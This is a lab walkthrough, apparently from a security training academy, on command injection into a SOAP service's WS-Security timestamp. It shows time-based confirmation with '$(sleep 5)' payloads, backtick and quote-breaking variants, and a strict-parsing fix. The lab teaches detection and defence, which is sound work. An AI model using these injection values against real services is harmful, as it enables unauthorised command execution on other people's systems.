# Walkthrough — Legacy agent service: a WS-Security timestamp checked by the shell

**Account:** `marcus.chen` (Operator) · **API:** SOAP 1.1, `http://127.0.0.1:8480/soap/AgentStatus` ·
**Worker:** `auth-agent-01` (Debian, `/bin/sh` = dash)

## 1. Read the WSDL

1. Copy your API key from **Developers** and fetch the WSDL:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...
   export NX=http://127.0.0.1:8480
   curl -s "$NX/soap/AgentStatus?wsdl"
   ```

   Two operations, `ListAgents` and `GetAgentStatus(agentName)`, and a documentation block that matters: every
   request carries a WS-Security `UsernameToken` with `wsse:Username`, `wsse:Password` (your API key) **and**
   `wsu:Created`, the time the request was created. Tokens more than five minutes old are refused as replays.

## 2. Call the service normally

2. A helper that sends `GetAgentStatus` with a chosen `wsu:Created` and prints the time the call took:

   ```bash
   status() {   # status <wsu:Created value as XML text>
     curl -s -o /dev/stderr -w '\n%{time_total}s\n' -H 'Content-Type: text/xml; charset=utf-8' \
       -H 'SOAPAction: "urn:nexaops:agent:status:v1/GetAgentStatus"' --data-binary @- "$NX/soap/AgentStatus" <<EOF
   <soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="urn:nexaops:agent:status:v1">
     <soapenv:Header>
       <wsse:Security xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
                      xmlns:wsu="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-utility-1.0.xsd">
         <wsse:UsernameToken>
           <wsse:Username>marcus.chen</wsse:Username>
           <wsse:Password Type="PasswordText">$NEXAOPS_API_KEY</wsse:Password>
           <wsu:Created>$1</wsu:Created>
         </wsse:UsernameToken>
       </wsse:Security>
     </soapenv:Header>
     <soapenv:Body>
       <t:GetAgentStatus><agentName>fra1-mon-01</agentName></t:GetAgentStatus>
     </soapenv:Body>
   </soapenv:Envelope>
   EOF
   }
   status "$(date -u +%Y-%m-%dT%H:%M:%SZ)"
   ```

   The answer is the agent's state, version, queue depth and last heartbeat, in well under a second.

3. Probe the timestamp check:

   ```bash
   status 2025-01-01T00:00:00Z                           # soap:Client "The security token has expired …"
   status "not a time"                                   # soap:Client "wsu:Created must be a UTC timestamp …"
   status "$(date -u +%Y-%m-%dT%H:%M:%SZ) - 2 minutes"   # the status: accepted as fresh!
   status "next friday"                                  # "expired", not "not a timestamp"
   ```

   A strict `xsd:dateTime` parser would refuse `… - 2 minutes` and `next friday`; this one understands relative
   dates, exactly as GNU `date -d` does. That is a strong sign the timestamp is handed to the `date` program —
   and maybe to a shell.

## 3. Confirm execution with a delay

4. Nothing a command prints comes back, so measure time instead. Put a command substitution in front of a valid
   timestamp (`$(…)` has no XML special characters, so it can go into the envelope as is):

   ```bash
   status '$(sleep 5)'"$(date -u +%Y-%m-%dT%H:%M:%SZ)"
   ```

   The agent status still comes back — the token is "fresh" — but only after about **5 seconds**. With
   `$(sleep 1)` it takes about one second: the delay follows the number, so the shell really runs it.

## 4. Execute the objective

5. The request above already meets the objective (a `sleep` of at least 4 seconds, observable in the response
   time). As raw HTTP:

```http
POST /soap/AgentStatus HTTP/1.1
Host: 127.0.0.1:8480
Content-Type: text/xml; charset=utf-8
SOAPAction: "urn:nexaops:agent:status:v1/GetAgentStatus"

<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="urn:nexaops:agent:status:v1">
  <soapenv:Header>
    <wsse:Security xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
                   xmlns:wsu="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-utility-1.0.xsd">
      <wsse:UsernameToken>
        <wsse:Username>marcus.chen</wsse:Username>
        <wsse:Password Type="PasswordText">nxo_live_...</wsse:Password>
        <wsu:Created>$(sleep 5)2026-12-03T08:00:00Z</wsu:Created>
      </wsse:UsernameToken>
    </wsse:Security>
  </soapenv:Header>
  <soapenv:Body>
    <t:GetAgentStatus><agentName>fra1-mon-01</agentName></t:GetAgentStatus>
  </soapenv:Body>
</soapenv:Envelope>
```

(Use the current UTC time after `$(sleep 5)` to get the status back; an old time gives the "expired" fault
after the same delay, which counts as well.) Other forms: ``…Z`sleep 5` `` (backticks) or
`…Z" +%s; sleep 5 #`, which closes the quoted argument and comments out the rest of the line.

## How completion is detected

`sleep` on the worker is an audit wrapper: it records its arguments and the request it belongs to. The Academy
marks the lab solved when `auth-agent-01` reports `sleep` calls adding up to at least 4 seconds inside a
`status.get` or `status.list` operation that itself took at least 4 seconds, in vulnerable mode. Shorter delays
do not count, and the timestamp text is never matched.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. A request with the current UTC time still returns the agent status; an old one still gets the "expired"
   fault.
3. `$(sleep 5)2026-…Z` now gets an immediate `soap:Client` fault, "wsu:Created must be a UTC timestamp such as
   2026-12-03T08:00:00Z.", and so do `… - 2 minutes` and `next friday`.

## Why the fix works

```python
CREATED_RE = re.compile(r"\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}(?:\.\d{1,6})?Z")
if not CREATED_RE.fullmatch(created):
    raise UserError(CREATED_MESSAGE)
stamp = datetime.strptime(created[:19], "%Y-%m-%dT%H:%M:%S").replace(tzinfo=timezone.utc)
```

The timestamp is parsed as data, by the same strict format WS-Security defines (`xsd:dateTime` in UTC), so no
program and no shell ever see it. Leniency was the warning sign: a check that accepts "next friday" is not
validating a timestamp, it is running one.
